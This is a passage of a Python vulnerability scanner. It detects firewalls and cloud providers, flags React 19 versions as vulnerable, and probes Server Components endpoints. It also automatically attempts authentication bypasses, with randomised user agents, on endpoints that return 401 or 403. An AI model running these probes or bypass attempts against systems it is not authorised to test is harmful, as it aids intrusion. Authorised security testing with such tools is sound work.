                waf_indicators['note'] = 'Imperva/Incapsula WAF protection detected'
        
        # Barracuda detection
        if ('barracuda' in server_header or
            'barracuda' in all_headers_str):
            detected_wafs.append('Barracuda')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'Barracuda'
                waf_indicators['note'] = 'Barracuda WAF protection detected'
        
        # F5 BIG-IP detection
        if ('f5' in server_header or
            'bigip' in server_header or
            'x-f5' in header_keys_lower):
            detected_wafs.append('F5 BIG-IP')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'F5 BIG-IP'
                waf_indicators['note'] = 'F5 BIG-IP WAF protection detected'
        
        # FortiWeb detection
        if ('fortiweb' in server_header or
            'fortinet' in server_header):
            detected_wafs.append('FortiWeb')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'FortiWeb'
                waf_indicators['note'] = 'FortiWeb WAF protection detected'
        
        # ModSecurity detection
        if ('mod_security' in server_header or
            'modsecurity' in server_header or
            'x-modsecurity' in header_keys_lower):
            detected_wafs.append('ModSecurity')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'ModSecurity'
                waf_indicators['note'] = 'ModSecurity WAF protection detected'
        
        # Citrix NetScaler detection
        if ('netscaler' in server_header or
            'citrix' in server_header or
            'ns-cache' in header_keys_lower):
            detected_wafs.append('Citrix NetScaler')
            waf_indicators['protected'] = True
            if not waf_indicators['waf_type']:
                waf_indicators['waf_type'] = 'Citrix NetScaler'
                waf_indicators['note'] = 'Citrix NetScaler WAF protection detected'
        
        # Check for generic WAF indicators (403 with specific response patterns)
        if response.status_code == 403:
            response_text = response.text.lower()
            if ('blocked' in response_text or
                'forbidden' in response_text or
                'access denied' in response_text or
                'security' in response_text):
                # Generic WAF detected but type unknown
                if not detected_wafs:
                    detected_wafs.append('Unknown WAF')
                    waf_indicators['protected'] = True
                    if not waf_indicators['waf_type']:
                        waf_indicators['waf_type'] = 'Unknown WAF'
                        waf_indicators['note'] = 'WAF protection detected (type unknown)'
        
        waf_indicators['waf_types_detected'] = detected_wafs
        
        return waf_indicators
    
    def detect_cloud_provider(self, url, response=None):
        """
        Detect cloud provider (AWS, Google Cloud, Azure) with versioning information.
        Returns dict with provider info, version, and confidence.
        """
        cloud_info = {
            'provider': None,
            'providers_detected': [],  # List of all detected providers
            'version': None,
            'version_info': {},
            'confidence': 'low',
            'indicators': []
        }
        
        if response is None:
            response = self.make_request(url)
        
        if not response:
            return cloud_info
        
        headers = response.headers
        headers_lower = {k.lower(): v.lower() if isinstance(v, str) else v for k, v in headers.items()}
        header_keys_lower = [k.lower() for k in headers.keys()]
        server_header = headers.get('Server', '').lower()
        all_headers_str = str(headers).lower()
        
        detected_providers = []
        
        # AWS Detection
        aws_indicators = []
        aws_version = None
        
        if ('x-amz-cf-id' in header_keys_lower or
            'x-amz-request-id' in header_keys_lower or
            'x-amzn-trace-id' in header_keys_lower or
            'x-amz-date' in header_keys_lower or
            'cloudfront' in server_header or
            'amazon' in server_header or
            'ec2' in all_headers_str or
            'aws' in all_headers_str):
            
            detected_providers.append('AWS')
            aws_indicators.append('AWS header detected')
            
            # AWS CloudFront version detection
            if 'x-amz-cf-id' in header_keys_lower:
                aws_indicators.append('CloudFront CDN')
                cloud_info['version_info']['service'] = 'CloudFront'
            
            # EC2 instance detection
            if 'ec2' in all_headers_str:
                aws_indicators.append('EC2 instance')
                cloud_info['version_info']['service'] = 'EC2'
            
            # Try to detect AWS region from headers
            for key in header_keys_lower:
                if 'region' in key or 'az' in key:
                    region_value = headers.get(key, '')
                    if region_value:
                        cloud_info['version_info']['region'] = region_value
                        break
            
            # AWS Lambda detection
            if 'lambda' in all_headers_str or 'x-amzn-requestid' in header_keys_lower:
                aws_indicators.append('Lambda function')
                cloud_info['version_info']['service'] = 'Lambda'
            
            if not cloud_info['version_info'].get('service'):
                cloud_info['version_info']['service'] = 'AWS'
            
            if not cloud_info['provider']:
                cloud_info['provider'] = 'AWS'
                cloud_info['confidence'] = 'high'
                cloud_info['indicators'] = aws_indicators
        
        # Google Cloud Detection
        gcp_indicators = []
        gcp_version = None
        
        if ('x-cloud-trace-context' in header_keys_lower or
            'x-goog' in all_headers_str or
            'google' in server_header or
            'gce' in all_headers_str or
            'gcp' in all_headers_str or
            'appengine' in all_headers_str or
            'cloud-run' in all_headers_str):
            
            detected_providers.append('Google Cloud')
            gcp_indicators.append('Google Cloud header detected')
            
            # Google App Engine detection
            if 'appengine' in all_headers_str or 'x-appengine' in header_keys_lower:
                gcp_indicators.append('App Engine')
                cloud_info['version_info']['service'] = 'App Engine'
                
                # Try to extract App Engine version
                for key in header_keys_lower:
                    if 'appengine' in key:
                        version_value = headers.get(key, '')
                        if version_value:
                            gcp_version = version_value
                            break
            
            # Google Cloud Run detection
            if 'cloud-run' in all_headers_str or 'x-cloud-run' in header_keys_lower:
                gcp_indicators.append('Cloud Run')
                cloud_info['version_info']['service'] = 'Cloud Run'
            
            # Google Compute Engine (GCE) detection
            if 'gce' in all_headers_str or 'compute' in all_headers_str:
                gcp_indicators.append('Compute Engine')
                cloud_info['version_info']['service'] = 'Compute Engine'
            
            # Try to detect GCP region
            for key in header_keys_lower:
                if 'region' in key or 'zone' in key:
                    region_value = headers.get(key, '')
                    if region_value:
                        cloud_info['version_info']['region'] = region_value
                        break
            
            if not cloud_info['version_info'].get('service'):
                cloud_info['version_info']['service'] = 'Google Cloud Platform'
            
            if not cloud_info['provider']:
                cloud_info['provider'] = 'Google Cloud'
                cloud_info['confidence'] = 'high'
                cloud_info['indicators'] = gcp_indicators
                if gcp_version:
                    cloud_info['version'] = gcp_version
        
        # Azure Detection
        azure_indicators = []
        azure_version = None
        
        if ('x-ms' in all_headers_str or
            'azure' in server_header or
            'azure' in all_headers_str or
            'microsoft-azure' in all_headers_str or
            any('x-ms-' in k for k in header_keys_lower)):
            
            detected_providers.append('Azure')
            azure_indicators.append('Azure header detected')
            
            # Azure App Service detection
            if 'x-aspnet-version' in header_keys_lower or 'x-powered-by' in header_keys_lower:
                powered_by = headers.get('X-Powered-By', '')
                if 'asp.net' in powered_by.lower():
                    azure_indicators.append('App Service')
                    cloud_info['version_info']['service'] = 'App Service'
                    
                    # Extract ASP.NET version
                    import re
                    aspnet_match = re.search(r'ASP\.NET[/\s]+(\d+\.\d+)', powered_by, re.IGNORECASE)
                    if aspnet_match:
                        azure_version = f"ASP.NET {aspnet_match.group(1)}"
            
            # Azure Functions detection
            if 'x-functions' in header_keys_lower or 'functions' in all_headers_str:
                azure_indicators.append('Functions')
                cloud_info['version_info']['service'] = 'Functions'
            
            # Azure Container Instances
            if 'x-container' in header_keys_lower:
                azure_indicators.append('Container Instances')
                cloud_info['version_info']['service'] = 'Container Instances'
            
            # Try to detect Azure region
            for key in header_keys_lower:
                if 'region' in key or 'location' in key:
                    region_value = headers.get(key, '')
                    if region_value:
                        cloud_info['version_info']['region'] = region_value
                        break
            
            if not cloud_info['version_info'].get('service'):
                cloud_info['version_info']['service'] = 'Azure'
            
            if not cloud_info['provider']:
                cloud_info['provider'] = 'Azure'
                cloud_info['confidence'] = 'high'
                cloud_info['indicators'] = azure_indicators
                if azure_version:
                    cloud_info['version'] = azure_version
        
        # Additional cloud detection via IP/hostname patterns (if available)
        try:
            from urllib.parse import urlparse
            parsed = urlparse(url)
            hostname = parsed.hostname or ''
            
            # AWS hostname patterns
            if ('.amazonaws.com' in hostname or
                '.cloudfront.net' in hostname or
                '.elb.amazonaws.com' in hostname):
                if 'AWS' not in detected_providers:
                    detected_providers.append('AWS')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'AWS'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('AWS hostname pattern')
            
            # Google Cloud hostname patterns
            if ('.appspot.com' in hostname or
                '.cloudfunctions.net' in hostname or
                '.run.app' in hostname or
                '.gcp.com' in hostname):
                if 'Google Cloud' not in detected_providers:
                    detected_providers.append('Google Cloud')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Google Cloud'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('GCP hostname pattern')
            
            # Azure hostname patterns
            if ('.azurewebsites.net' in hostname or
                '.azure.com' in hostname or
                '.azurestaticapps.net' in hostname):
                if 'Azure' not in detected_providers:
                    detected_providers.append('Azure')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Azure'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Azure hostname pattern')
            
            # DigitalOcean detection
            if ('.digitaloceanspaces.com' in hostname or
                '.do' in hostname or
                'digitalocean' in hostname):
                if 'DigitalOcean' not in detected_providers:
                    detected_providers.append('DigitalOcean')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'DigitalOcean'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('DigitalOcean hostname pattern')
                    cloud_info['version_info']['service'] = 'DigitalOcean'
            
            # Oracle Cloud detection
            if ('.oraclecloud.com' in hostname or
                '.ocir.io' in hostname or
                'oraclecloud' in hostname):
                if 'Oracle Cloud' not in detected_providers:
                    detected_providers.append('Oracle Cloud')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Oracle Cloud'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Oracle Cloud hostname pattern')
                    cloud_info['version_info']['service'] = 'Oracle Cloud'
            
            # IBM Cloud detection
            if ('.bluemix.net' in hostname or
                '.cloud.ibm.com' in hostname or
                'ibmcloud' in hostname):
                if 'IBM Cloud' not in detected_providers:
                    detected_providers.append('IBM Cloud')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'IBM Cloud'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('IBM Cloud hostname pattern')
                    cloud_info['version_info']['service'] = 'IBM Cloud'
            
            # Alibaba Cloud detection
            if ('.aliyuncs.com' in hostname or
                '.alicloud.com' in hostname or
                'aliyun' in hostname):
                if 'Alibaba Cloud' not in detected_providers:
                    detected_providers.append('Alibaba Cloud')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Alibaba Cloud'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Alibaba Cloud hostname pattern')
                    cloud_info['version_info']['service'] = 'Alibaba Cloud'
            
            # Tencent Cloud detection
            if ('.qcloud.com' in hostname or
                '.tencentcloudapi.com' in hostname or
                'tencent' in hostname):
                if 'Tencent Cloud' not in detected_providers:
                    detected_providers.append('Tencent Cloud')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Tencent Cloud'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Tencent Cloud hostname pattern')
                    cloud_info['version_info']['service'] = 'Tencent Cloud'
            
            # Vultr detection
            if ('.vultr.com' in hostname or
                'vultr' in hostname):
                if 'Vultr' not in detected_providers:
                    detected_providers.append('Vultr')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Vultr'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Vultr hostname pattern')
                    cloud_info['version_info']['service'] = 'Vultr'
            
            # Linode/Akamai detection
            if ('.linode.com' in hostname or
                '.linodeusercontent.com' in hostname or
                'linode' in hostname):
                if 'Linode' not in detected_providers:
                    detected_providers.append('Linode')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Linode'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Linode hostname pattern')
                    cloud_info['version_info']['service'] = 'Linode'
            
            # Hetzner detection
            if ('.hetzner.cloud' in hostname or
                '.hetzner.com' in hostname or
                'hetzner' in hostname):
                if 'Hetzner' not in detected_providers:
                    detected_providers.append('Hetzner')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Hetzner'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Hetzner hostname pattern')
                    cloud_info['version_info']['service'] = 'Hetzner'
            
            # OVH detection
            if ('.ovh.net' in hostname or
                '.ovhcloud.com' in hostname or
                'ovh' in hostname):
                if 'OVH' not in detected_providers:
                    detected_providers.append('OVH')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'OVH'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('OVH hostname pattern')
                    cloud_info['version_info']['service'] = 'OVH'
            
            # Scaleway detection
            if ('.scw.cloud' in hostname or
                '.scaleway.com' in hostname or
                'scaleway' in hostname):
                if 'Scaleway' not in detected_providers:
                    detected_providers.append('Scaleway')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Scaleway'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Scaleway hostname pattern')
                    cloud_info['version_info']['service'] = 'Scaleway'
            
            # Cloudflare Pages/Workers (edge computing)
            if ('.pages.dev' in hostname or
                '.workers.dev' in hostname or
                'cloudflarepages' in hostname):
                if 'Cloudflare' not in detected_providers:
                    detected_providers.append('Cloudflare')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Cloudflare'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Cloudflare edge hostname pattern')
                    if '.pages.dev' in hostname:
                        cloud_info['version_info']['service'] = 'Cloudflare Pages'
                    elif '.workers.dev' in hostname:
                        cloud_info['version_info']['service'] = 'Cloudflare Workers'
            
            # Vercel detection (hosting platform)
            if ('.vercel.app' in hostname or
                '.vercel.com' in hostname or
                'vercel' in hostname):
                if 'Vercel' not in detected_providers:
                    detected_providers.append('Vercel')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Vercel'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Vercel hostname pattern')
                    cloud_info['version_info']['service'] = 'Vercel'
            
            # Netlify detection (hosting platform)
            if ('.netlify.app' in hostname or
                '.netlify.com' in hostname or
                'netlify' in hostname):
                if 'Netlify' not in detected_providers:
                    detected_providers.append('Netlify')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Netlify'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Netlify hostname pattern')
                    cloud_info['version_info']['service'] = 'Netlify'
            
            # Render detection (hosting platform)
            if ('.render.com' in hostname or
                'render' in hostname):
                if 'Render' not in detected_providers:
                    detected_providers.append('Render')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Render'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Render hostname pattern')
                    cloud_info['version_info']['service'] = 'Render'
            
            # Railway detection (hosting platform)
            if ('.railway.app' in hostname or
                'railway' in hostname):
                if 'Railway' not in detected_providers:
                    detected_providers.append('Railway')
                if not cloud_info['provider']:
                    cloud_info['provider'] = 'Railway'
                    cloud_info['confidence'] = 'high'
                    cloud_info['indicators'].append('Railway hostname pattern')
                    cloud_info['version_info']['service'] = 'Railway'
            
            # Check for generic cloud indicators (catch-all for unknown providers)
            # Look for common cloud hosting patterns that might indicate other providers
            if not cloud_info['provider']:
                # Check for CDN/edge patterns
                if any(pattern in hostname for pattern in ['.cdn.', '.edge.', '.static.', '.assets.']):
                    if 'Other/Unknown' not in detected_providers:
                        detected_providers.append('Other/Unknown')
                    cloud_info['provider'] = 'Other/Unknown'
                    cloud_info['confidence'] = 'low'
                    cloud_info['indicators'].append('Generic CDN/edge pattern detected')
                    cloud_info['version_info']['service'] = 'CDN/Edge (Unknown)'
                
                # Check for common cloud subdomain patterns
                elif any(pattern in hostname for pattern in ['.cloud.', '.hosting.', '.server.', '.compute.']):
                    if 'Other/Unknown' not in detected_providers:
                        detected_providers.append('Other/Unknown')
                    cloud_info['provider'] = 'Other/Unknown'
                    cloud_info['confidence'] = 'low'
                    cloud_info['indicators'].append('Generic cloud subdomain pattern detected')
                    cloud_info['version_info']['service'] = 'Cloud Hosting (Unknown)'
        except Exception:
            pass
        
        cloud_info['providers_detected'] = detected_providers
        
        return cloud_info
    
    def check_headers(self, url):
        """Check response headers for React/Next.js indicators"""
        indicators = {
            'nextjs': False,
            'react_server': False,
            'version_hint': None
        }
        
        response = self.make_request(url, method='GET')
        if not response:
            return None, indicators
        
        # Check headers
        powered_by = response.headers.get('X-Powered-By', '')
        if 'Next.js' in powered_by:
            indicators['nextjs'] = True
            self.log(f"Found Next.js in headers: {url}", "FOUND")
        
        # Check for RSC content type
        content_type = response.headers.get('Content-Type', '')
        if 'application/x-next-rsc' in content_type:
            indicators['react_server'] = True
            self.log(f"Found RSC content-type: {url}", "FOUND")
        
        return response, indicators
    
    def check_javascript_bundles(self, url, response):
        """Analyze JavaScript bundles for React versions - UPDATED"""
        findings = {
            'vulnerable_version': False,
            'react_version': None,
            'server_components': False,
            'react_19_detected': False,
            'rsc_enabled': False,
            'js_bundles_analyzed': 0,
            'js_bundles_found': 0,
            'framework_detected': None,  # Track which RSC framework is detected
            'rsc_frameworks': []  # List of detected RSC frameworks
        }

        try:
            # Find JS file references
            js_pattern = r'(?:src|href)=["\']([^"\']*\.js[^"\']*)["\']'
            js_links = re.findall(js_pattern, response.text)
            findings['js_bundles_found'] = len(js_links)

            # Check first 10 JS files
            for js_path in js_links[:10]:
                js_url = urljoin(url, js_path)

                js_response = self.make_request(js_url)
                if not js_response:
                    continue

                findings['js_bundles_analyzed'] += 1
                js_content = js_response.text
                
                # NEW: More specific React 19 detection
                if re.search(r'"version"\s*:\s*"19\.[0-2]\.', js_content):
                    findings['react_19_detected'] = True
                    self.log(f"Found React 19.x: {js_url}", "FOUND")
                
                # Check for React Server Components and RSC frameworks
                if 'react-server-dom' in js_content:
                    findings['server_components'] = True
                    findings['rsc_enabled'] = True
                    self.log(f"Found react-server-dom in {js_url}", "FOUND")
                
                # Detect specific RSC frameworks (React Router RSC, Vite RSC, Parcel RSC, RedwoodSDK, Waku)
                framework_patterns = {
                    'React Router RSC': [r'@react-router|react-router.*rsc|react-router.*server'],
                    'Vite RSC Plugin': [r'@vitejs/plugin-rsc|vite.*rsc'],
                    'Parcel RSC Plugin': [r'@parcel/rsc|parcel.*rsc'],
                    'RedwoodSDK': [r'rwsdk|@redwoodjs|redwood.*sdk'],
                    'Waku': [r'waku|@waku'],
                }
                
                for framework_name, patterns in framework_patterns.items():
                    for pattern in patterns:
                        if re.search(pattern, js_content, re.IGNORECASE):
                            if framework_name not in findings['rsc_frameworks']:
                                findings['rsc_frameworks'].append(framework_name)
                                findings['framework_detected'] = framework_name
                                self.log(f"Found {framework_name} in {js_url}", "FOUND")
                
                # Check for vulnerable versions (React 19.0.0, 19.1.0, 19.1.1, 19.2.0)
                # Includes all three RSC packages: webpack, parcel, and turbopack
                version_patterns = [
                    # react-server-dom-webpack
                    r'react-server-dom-webpack["\']?\s*:\s*["\']19\.0\.0["\']',
                    r'react-server-dom-webpack["\']?\s*:\s*["\']19\.1\.[0-1]["\']',
                    r'react-server-dom-webpack["\']?\s*:\s*["\']19\.2\.0["\']',
                    r'react-server-dom-webpack@19\.0\.0',
                    r'react-server-dom-webpack@19\.1\.[0-1]',
                    r'react-server-dom-webpack@19\.2\.0',
                    # react-server-dom-parcel
                    r'react-server-dom-parcel["\']?\s*:\s*["\']19\.0\.0["\']',
                    r'react-server-dom-parcel["\']?\s*:\s*["\']19\.1\.[0-1]["\']',
                    r'react-server-dom-parcel["\']?\s*:\s*["\']19\.2\.0["\']',
                    r'react-server-dom-parcel@19\.0\.0',
                    r'react-server-dom-parcel@19\.1\.[0-1]',
                    r'react-server-dom-parcel@19\.2\.0',
                    # react-server-dom-turbopack
                    r'react-server-dom-turbopack["\']?\s*:\s*["\']19\.0\.0["\']',
                    r'react-server-dom-turbopack["\']?\s*:\s*["\']19\.1\.[0-1]["\']',
                    r'react-server-dom-turbopack["\']?\s*:\s*["\']19\.2\.0["\']',
                    r'react-server-dom-turbopack@19\.0\.0',
                    r'react-server-dom-turbopack@19\.1\.[0-1]',
                    r'react-server-dom-turbopack@19\.2\.0',
                    # React core versions
                    r'"react":\s*"19\.0\.0"',
                    r'"react":\s*"19\.1\.[0-1]"',
                    r'"react":\s*"19\.2\.0"',
                ]
                
                for pattern in version_patterns:
                    match = re.search(pattern, js_content)
                    if match:
                        findings['vulnerable_version'] = True
                        findings['react_version'] = match.group(0)
                        self.log(f"CONFIRMED VULNERABLE VERSION: {match.group(0)}", "FOUND")
                        break
                
                if findings['vulnerable_version']:
                    break
            
            return findings
        
        except Exception as e:
            self.log(f"Error analyzing JS bundles: {str(e)}", "ERROR")
            return findings
    
    def check_rsc_endpoints(self, url):
        """Check for React Server Component endpoints - EXPANDED v2.14"""
        # Expanded endpoint list for better coverage
        endpoints = [
            # Standard Next.js RSC endpoints
            '/_next/rsc',
            '/api/__nextjs_action',
            '/_next/data/development/index.json',
            '/_next/data/production/index.json',
            '/actions',
            '/_next/data',
            # Additional RSC endpoints (Suggestion 1)
            '/_rsc',
            '/rsc',
            '/__rsc__',
            '/actions/rsc',
            '/.next/server-reference-manifest.json',
            '/_next/static/chunks/app-pages-manifest.json',
            '/api/trpc',  # tRPC sometimes uses RSC
            # Server Actions endpoints (Suggestion 2)
            '/api/action',
            '/_next/server-action',
        ]
        
        found_endpoints = []
        
        for endpoint in endpoints:
            test_url = urljoin(url, endpoint)
            
            # Try POST with RSC headers
            response = self.make_request(
                test_url,
                method='POST',
                headers={
                    'Content-Type': 'text/x-component',
                    'Next-Action': 'test',
                    'RSC': '1'
                }
            )
            
            if response and response.status_code in [200, 400, 405, 500]:
                # Enhanced Flight protocol fingerprinting (Suggestion 4)
                is_rsc = False
                flight_markers_found = []
                streaming_detected = False

                if response.text:
                    # Improved Flight protocol patterns (more specific than just $$)
                    flight_patterns = {
                        r'\$L\d+': 'Lazy component reference',
                        r'\$T\d+': 'Template reference',
                        r'\["\$","': 'Stream format start',
                        r'"createFromFetch"': 'Client deserializer',
                        r'react-server-dom': 'RSC DOM package',
                        r'\$undefined': 'Undefined marker',
                        r'\$Sreact': 'React symbol',
                        r'Symbol\(react': 'React symbol ref',
                        r'react\.element': 'React element marker',
                        r'react\.suspense': 'React suspense marker',
                    }

                    for pattern, description in flight_patterns.items():
                        if re.search(pattern, response.text):
                            is_rsc = True
                            flight_markers_found.append(description)

                # Check for streaming patterns (Suggestion 5)
                content_type = response.headers.get('Content-Type', '')
                transfer_encoding = response.headers.get('Transfer-Encoding', '')

                if 'text/x-component' in content_type:
                    streaming_detected = True
                    flight_markers_found.append('RSC content-type (text/x-component)')
                if 'application/rsc+json' in content_type:
                    streaming_detected = True
                    flight_markers_found.append('RSC JSON content-type')
                if 'chunked' in transfer_encoding:
                    streaming_detected = True
                    flight_markers_found.append('Chunked transfer (streaming)')

                found_endpoints.append({
                    'url': test_url,
                    'status': response.status_code,
                    'method': 'POST',
                    'flight_protocol': is_rsc,
                    'streaming': streaming_detected,
                    'markers': flight_markers_found
                })

                if is_rsc:
                    self.log(f"RSC Flight protocol CONFIRMED: {test_url} - {', '.join(flight_markers_found[:3])}", "FOUND")
                elif streaming_detected:
                    self.log(f"RSC streaming detected: {test_url}", "FOUND")
                else:
                    self.log(f"Found endpoint: {test_url} (Status: {response.status_code})", "FOUND")
            
            # Also try GET
            response = self.make_request(test_url)
            if response and response.status_code in [200, 400, 405]:
                if not any(e['url'] == test_url for e in found_endpoints):
                    found_endpoints.append({
                        'url': test_url,
                        'status': response.status_code,
                        'method': 'GET',
                        'flight_protocol': False
                    })
                    self.log(f"Found RSC endpoint: {test_url} (Status: {response.status_code})", "FOUND")

        return found_endpoints

    def try_auth_bypass_for_endpoint(self, url, endpoint):
        """
        Try various auth bypass techniques for a specific RSC endpoint.
        Called when endpoint returns 400, 401, or 403.
        Returns auth bypass results including successful bypasses and Flight protocol detection.
        """
        bypass_results = {
            'tested': True,
            'total_attempts': 0,
            'successful_bypasses': [],
            'interesting_responses': [],
            'flight_protocol_on_bypass': False,
            'flight_markers_found': [],
            'best_bypass': None,
        }

        if not self.enable_auth_bypass:
            bypass_results['tested'] = False
            return bypass_results

        bypasses = generate_auth_bypass_attempts(url, endpoint)
        bypass_results['total_attempts'] = len(bypasses)

        self.log(f"Testing {len(bypasses)} auth bypass techniques for {endpoint}...", "INFO")

        for i, bypass_info in enumerate(bypasses):
            desc, method, bypass_url, extra_headers = bypass_info
            self._auth_bypass_attempts += 1

            # Rate limit to avoid overwhelming target
            if i > 0 and i % 10 == 0:
                time.sleep(0.5)

            # Build headers
            headers = {
                'Content-Type': 'text/x-component',
                'Next-Action': 'test',
                'RSC': '1',
                'User-Agent': self.get_random_user_agent(),
            }

            # Handle content-type override
            extra_headers_copy = extra_headers.copy()
            if 'Content-Type-Override' in extra_headers_copy:
                ct = extra_headers_copy.pop('Content-Type-Override')
                if ct:
                    headers['Content-Type'] = ct
                else:
                    del headers['Content-Type']

            # Merge extra headers
            headers.update(extra_headers_copy)

            try:
                response = self.make_request(
                    bypass_url,
                    method=method,
                    headers=headers
                )

                if not response:
                    continue

                status = response.status_code

                # Success = not 401/403 (got past authentication)
                if status not in [401, 403]:
                    # Check for Flight protocol markers in response
                    is_rsc = False
                    flight_markers = []

                    if response.text:
                        for pattern, description in FLIGHT_PROTOCOL_PATTERNS.items():
                            if re.search(pattern, response.text):
                                is_rsc = True
                                flight_markers.append(description)

                    # Also check Content-Type
                    content_type = response.headers.get('Content-Type', '')
                    if 'text/x-component' in content_type or 'rsc' in content_type.lower():
                        is_rsc = True
                        flight_markers.append('RSC content-type')

                    if status == 200:
                        self._auth_bypass_successes += 1
                        bypass_entry = {
                            'technique': desc,
                            'method': method,
                            'url': bypass_url,
                            'status': status,
                            'flight_protocol': is_rsc,
                            'flight_markers': flight_markers,
                            'response_preview': response.text[:200] if response.text else ''
                        }
                        bypass_results['successful_bypasses'].append(bypass_entry)

                        if is_rsc:
                            bypass_results['flight_protocol_on_bypass'] = True
                            bypass_results['flight_markers_found'].extend(flight_markers)
                            self.log(f"[\033[92m✓\033[0m] AUTH BYPASS + RSC: {desc} - HTTP {status}", "FOUND")

                            # Track the best bypass (one with Flight protocol)
                            if not bypass_results['best_bypass'] or not bypass_results['best_bypass'].get('flight_protocol'):
                                bypass_results['best_bypass'] = bypass_entry
                        else:
                            self.log(f"[\033[93m?\033[0m] Auth bypass: {desc} - HTTP {status} (no RSC)", "FOUND")
                            if not bypass_results['best_bypass']:
                                bypass_results['best_bypass'] = bypass_entry

                    elif status not in [401, 403, 404]:
                        # Interesting non-auth response (400, 405, 500, etc.)
                        bypass_results['interesting_responses'].append({
                            'technique': desc,
                            'method': method,
                            'url': bypass_url,
                            'status': status,
                            'flight_protocol': is_rsc,
                            'flight_markers': flight_markers,
                        })

                        if is_rsc:
                            bypass_results['flight_protocol_on_bypass'] = True
                            bypass_results['flight_markers_found'].extend(flight_markers)
                            self.log(f"[\033[93m?\033[0m] Interesting + RSC: {desc} - HTTP {status}", "FOUND")

            except Exception as e:
                self.log(f"Bypass test error ({desc}): {str(e)[:50]}", "WARN")
                continue

        # Deduplicate flight markers
        bypass_results['flight_markers_found'] = list(set(bypass_results['flight_markers_found']))

        # Summary logging
        if bypass_results['successful_bypasses']:
            self.log(f"[\033[92mAUTH BYPASS\033[0m] Found {len(bypass_results['successful_bypasses'])} bypass(es) for {endpoint}", "FOUND")
            if bypass_results['flight_protocol_on_bypass']:
                self.log(f"[\033[91mCRITICAL\033[0m] Flight protocol confirmed on bypassed endpoint!", "FOUND")
        elif bypass_results['total_attempts'] > 0 and len(bypass_results['successful_bypasses']) == 0:
            # All auth bypass attempts failed - track as blocked
            # Note: This will be tracked when processing the result in scan_target
            pass

        return bypass_results

    def check_rsc_endpoints_with_auth_bypass(self, url):
        """
        Check for RSC endpoints with automatic auth bypass testing.
        Enhanced version of check_rsc_endpoints that tries bypasses on 401/403.
        """
        endpoints = [
            '/_next/rsc',
            '/api/__nextjs_action',
            '/_next/data/development/index.json',
            '/_next/data/production/index.json',
            '/actions',
            '/_next/data',
            '/_rsc',
            '/rsc',
            '/__rsc__',
            '/actions/rsc',
            '/.next/server-reference-manifest.json',
            '/_next/static/chunks/app-pages-manifest.json',
            '/api/trpc',
            '/api/action',
            '/_next/server-action',
        ]

        found_endpoints = []
        auth_bypass_results = {
            'tested': False,
            'endpoints_requiring_auth': [],
            'bypasses_found': [],
            'total_bypasses_attempted': 0,
            'successful_bypass_count': 0,
            'flight_protocol_on_bypass': False,
        }

        for endpoint in endpoints:
            test_url = urljoin(url, endpoint)

            # Try POST with RSC headers
            response = self.make_request(
                test_url,
                method='POST',
                headers={
                    'Content-Type': 'text/x-component',
                    'Next-Action': 'test',
                    'RSC': '1'
                }
            )

            if not response:
                continue

            status_code = response.status_code

            # Check for auth-blocked responses - trigger auth bypass
            if status_code in [401, 403] and self.enable_auth_bypass:
                self.log(f"Auth bypass: {url} - {endpoint} returned {status_code}, trying bypasses...", "INFO")
                # Track as application-level block (distinct from proxy-level blocks)
                try:
                    parsed_host = urlparse(url).netloc
                    self.dead_host_tracker.mark_app_blocked(parsed_host, status_code)
                except Exception:
                    pass
                auth_bypass_results['tested'] = True
                auth_bypass_results['endpoints_requiring_auth'].append({
                    'endpoint': endpoint,
                    'status': status_code
                })

                # Try auth bypass techniques
                bypass_result = self.try_auth_bypass_for_endpoint(url, endpoint)
                auth_bypass_results['total_bypasses_attempted'] += bypass_result['total_attempts']

                if bypass_result['successful_bypasses']:
                    auth_bypass_results['successful_bypass_count'] += len(bypass_result['successful_bypasses'])
                    auth_bypass_results['bypasses_found'].append({
                        'endpoint': endpoint,
                        'original_status': status_code,
                        'bypasses': bypass_result['successful_bypasses'],
                        'best_bypass': bypass_result['best_bypass'],
                        'flight_protocol': bypass_result['flight_protocol_on_bypass'],
                    })

                    if bypass_result['flight_protocol_on_bypass']:
                        auth_bypass_results['flight_protocol_on_bypass'] = True

